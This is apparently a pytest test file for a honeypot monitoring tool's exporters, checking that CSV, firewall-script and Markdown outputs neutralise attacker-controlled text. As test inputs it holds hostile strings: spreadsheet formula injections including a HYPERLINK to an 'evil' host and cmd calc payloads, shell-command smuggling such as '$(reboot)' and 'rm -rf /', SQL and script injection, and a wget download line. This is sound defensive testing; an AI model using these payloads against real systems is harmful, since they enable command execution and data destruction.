"""services/exporters.py: CSV, JSON, firewall scripts and the Markdown incident report."""

import csv
import io
import ipaddress
import json
import re

import pytest

from services.exporters import (
    alerts_to_csv,
    build_incident_markdown,
    build_iptables_script,
    build_ufw_script,
    extract_ips_from_plain_blocklist,
    sessions_to_csv,
    to_pretty_json,
)
from services.normalizer import compute_session_store_health, normalize_alert, normalize_session

SHA = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"

ALERT_HEADER = [
    "timestamp", "severity", "score", "protocol", "source_ip", "source_port", "target_port", "node_id",
    "session_id", "event_type", "technique", "technique_name", "tactic", "alert_reason", "username", "password",
    "auth_success", "command", "http_method", "http_path", "http_user_agent", "extracted_url", "file_name",
    "sha256", "country", "city", "tags",
]
SESSION_HEADER = [
    "session_id", "source_ip", "protocol", "kind", "node_id", "start", "end", "duration_label", "login_attempts",
    "successful_login", "command_count", "download_count", "stages", "family_labels", "max_severity",
    "risk_score", "tags",
]


def rows(text):
    return list(csv.reader(io.StringIO(text)))


def sample_alert(**payload):
    return normalize_alert({
        "timestamp": "2026-12-20T10:00:00Z", "severity": "HIGH", "score": 40, "protocol": "SSH",
        "source_ip": "45.142.120.11", "source_port": 40001, "target_port": 22, "session_id": "s1",
        "event_type": "file_download", "technique": "T1105", "alert_reason": "descarcare fisier suspect: http://x/y",
        "credentials": {"username": "root", "password": "p,a\"ss\nword", "success": True},
        "geo": {"country": "RO", "city": "Iasi"},
        "payload_details": {"command": "wget http://x/y", "extracted_url": "http://x/y", "sha256": SHA.upper(),
                            "file_name": "x86, \"quoted\"", **payload},
    })


# --- CSV ---------------------------------------------------------------------------------------

def test_alerts_csv_header_and_row():
    out = rows(alerts_to_csv([sample_alert()]))
    assert out[0] == ALERT_HEADER
    row = dict(zip(out[0], out[1]))
    assert row["sha256"] == SHA and row["file_name"] == 'x86, "quoted"'
    assert row["password"] == 'p,a"ss\nword'  # quoting keeps commas, quotes and newlines in one cell
    assert row["alert_reason"] == "suspicious file download: http://x/y"
    assert row["country"] == "RO" and row["auth_success"] == "True" and row["tactic"] == "Command & Control"
    assert set(row["tags"].split(";")) == {"AUTH_OK", "MALWARE_HASH", "PAYLOAD_URL"}
    assert len(out) == 2


def test_alerts_csv_empty_and_minimal():
    assert rows(alerts_to_csv([])) == [ALERT_HEADER]
    out = rows(alerts_to_csv([normalize_alert({}), {}]))
    assert len(out) == 3 and all(len(r) == len(ALERT_HEADER) for r in out)


def test_sessions_csv():
    s = normalize_session({"session_id": "s1", "source_ip": "1.2.3.4", "protocol": "SSH",
                           "commands": ["a", "b"], "downloads": ["u"], "stages": ["conectare", "comenzi"],
                           "successful_login": "root:root", "duration_seconds": 3.0},
                          {"1.2.3.4": ["scanner web"]}, {})
    out = rows(sessions_to_csv([s]))
    assert out[0] == SESSION_HEADER
    row = dict(zip(out[0], out[1]))
    assert row["command_count"] == "2" and row["download_count"] == "1" and row["stages"] == "conectare -> comenzi"
    assert row["family_labels"] == "web scanner" and row["duration_label"] == "3.0s"
    assert rows(sessions_to_csv([])) == [SESSION_HEADER]
    assert len(rows(sessions_to_csv([normalize_session({}), {}]))) == 3


@pytest.mark.parametrize("evil", [
    "=HYPERLINK(\"http://evil\",\"x\")", "+cmd|' /C calc'!A0", "-2+3+cmd|' /C calc'!A0", "@SUM(1+1)*cmd",
    "\t=1+1", "\r=1+1",
])
def test_csv_formula_injection_is_neutralized(evil):
    al = normalize_alert({"source_ip": "1.2.3.4", "protocol": "HTTP",
                          "credentials": {"username": evil, "password": evil},
                          "payload_details": {"command": evil, "http_user_agent": evil, "http_path": evil,
                                              "file_name": evil}})
    row = dict(zip(*rows(alerts_to_csv([al]))))
    for field in ("username", "password", "command", "http_user_agent", "http_path", "file_name"):
        assert row[field] == "'" + evil, field
    s = normalize_session({"session_id": evil, "source_ip": "1.2.3.4", "successful_login": evil})
    srow = dict(zip(*rows(sessions_to_csv([s]))))
    assert srow["session_id"] == "'" + evil and srow["successful_login"] == "'" + evil


def test_csv_leaves_numbers_and_normal_text_alone():
    al = normalize_alert({"score": 7, "source_port": 1, "payload_details": {"command": "ls -la"}})
    row = dict(zip(*rows(alerts_to_csv([al]))))
    assert row["score"] == "7" and row["command"] == "ls -la"


# --- JSON --------------------------------------------------------------------------------------

def test_pretty_json_roundtrip_unicode():
    data = {"x": "\u0219\u021b \U0001F4A3 <script>", "n": [1, None]}
    text = to_pretty_json(data)
    assert text.endswith("\n") and "\u0219" in text and json.loads(text) == data


# --- blocklist / firewall scripts -------------------------------------------------------------------

HOSTILE_BLOCKLIST = "\n".join([
    "# comment line",
    "45.142.120.11",
    "  103.77.1.9   score=90",
    "45.142.120.11",                 # duplicate
    "$(reboot)",
    "1.2.3.4;rm -rf /",
    "`id`",
    "999.1.1.1",
    "1.2.3.4/24",
    "fe80::1%eth0",
    "2001:DB8::0001",
    "<script>alert(1)</script>",
    "'; DROP TABLE x; --",
    "",
    "\x00\x1b[31m",
])


def test_extract_ips_only_valid_addresses():
    ips = extract_ips_from_plain_blocklist(HOSTILE_BLOCKLIST)
    assert ips == ["45.142.120.11", "103.77.1.9", "2001:db8::1"]
    assert extract_ips_from_plain_blocklist("") == [] and extract_ips_from_plain_blocklist(None) == []


def _rule_targets(script):
    return re.findall(r"-s (\S+) -j DROP", script) + re.findall(r"deny from (\S+) to any", script)


@pytest.mark.parametrize("builder", [build_iptables_script, build_ufw_script])
def test_scripts_contain_only_valid_ips(builder):
    feed = ["45.142.120.11", "$(reboot)", "1.2.3.4; rm -rf /", "`id`", "2001:db8::1", "fe80::1%eth0", "", None, 5]
    script = builder(feed)
    assert script.startswith("#!/usr/bin/env bash\n") and "set -euo pipefail" in script
    targets = _rule_targets(script)
    assert sorted(targets) == ["2001:db8::1", "45.142.120.11"]
    for t in targets:
        ipaddress.ip_address(t)
    for bad in ("$(", "`", "rm -rf", "%eth0"):
        assert bad not in script
    assert "# Total attacker IPs: 2" in script


def test_iptables_uses_ip6tables_for_ipv6():
    script = build_iptables_script(["45.142.120.11", "2001:db8::1"])
    assert 'iptables -A "$CHAIN" -s 45.142.120.11 -j DROP' in script
    assert 'ip6tables -A "$CHAIN" -s 2001:db8::1 -j DROP' in script
    assert 'iptables -A "$CHAIN" -s 2001:db8::1' not in script.replace("ip6tables", "IP6")


@pytest.mark.parametrize("builder", [build_iptables_script, build_ufw_script])
def test_scripts_empty(builder):
    script = builder([])
    assert "# No attacker IPs currently eligible for blocking." in script and _rule_targets(script) == []


# --- incident report ---------------------------------------------------------------------------

def test_incident_markdown_empty_inputs():
    md = build_incident_markdown({}, {}, [], [], [], None)
    assert md.startswith("# HONEYPOT SOC") and md.endswith("\n")
    assert "No honeytoken access recorded" in md and "Total Events:** `0`" in md
    md2 = build_incident_markdown({}, compute_session_store_health(0, []), [], [], [], {"techniques": None})
    assert "0 / 2000" in md2


def test_incident_markdown_full():
    ht = normalize_alert({"timestamp": "t", "source_ip": "1.2.3.4", "protocol": "SSH",
                          "alert_reason": "citeste fisier-momeala (parola Wi-Fi din hostapd.conf): cat hostapd.conf",
                          "recommendation": "Inchide in firewall porturile pe care nu le folosesti."})
    md = build_incident_markdown(
        stats={"total_events": 9, "total_alerts": 3, "alerts_by_severity": {"HIGH": 2},
               "alerts_by_protocol": {"SSH": 3}, "top_ips": [{"ip": "1.2.3.4", "count": 3}],
               "top_credentials": [{"credentials": "root:toor", "count": 2}]},
        sessions_health=compute_session_store_health(10, [{"protocol": "SSH"}]),
        normalized_alerts=[ht, ht],
        campaigns=[{"size": 2, "ips": ["1.2.3.4", "5.6.7.8"], "reasons": ["same malware file"]}],
        families=[{"label": "web scanner", "size": 1, "common_behavior": ["proto:HTTP"]}],
        navigator={"techniques": [{"techniqueID": "T1110", "comment": "Brute Force", "score": 4}]},
    )
    assert "| HIGH | 2 |" in md and "| SSH | 3 |" in md and "`1.2.3.4`" in md and "`root:toor`" in md
    assert "reads decoy file (Wi-Fi password from hostapd.conf)" in md
    assert "(2x) Close the ports you do not use in the firewall." in md
    assert "Campaign #1" in md and "Family `web scanner`" in md and "`T1110`" in md


def test_markdown_report_neutralises_attacker_text():
    """A password with backticks + an image link must not become a live image in the report."""
    from services.exporters import build_incident_markdown
    stats = {"top_credentials": [{"credentials": "root:`x` ![](http://evil/x) <img src=y>", "count": 3}]}
    honey = [{"honeytoken_hit": True, "timestamp": "t", "source_ip": "1.2.3.4", "protocol": "SSH",
              "alert_reason": "login with [link](http://evil) \n# heading"}]
    md = build_incident_markdown(stats, {}, honey, [], [], {})
    # the password sits in a code span that its own backticks cannot close
    assert "``root:`x` ![](http://evil/x) <img src=y>``" in md
    # the reason is escaped: no link syntax, no new heading line
    assert "\\[link\\](http://evil)" in md and "\n# heading" not in md
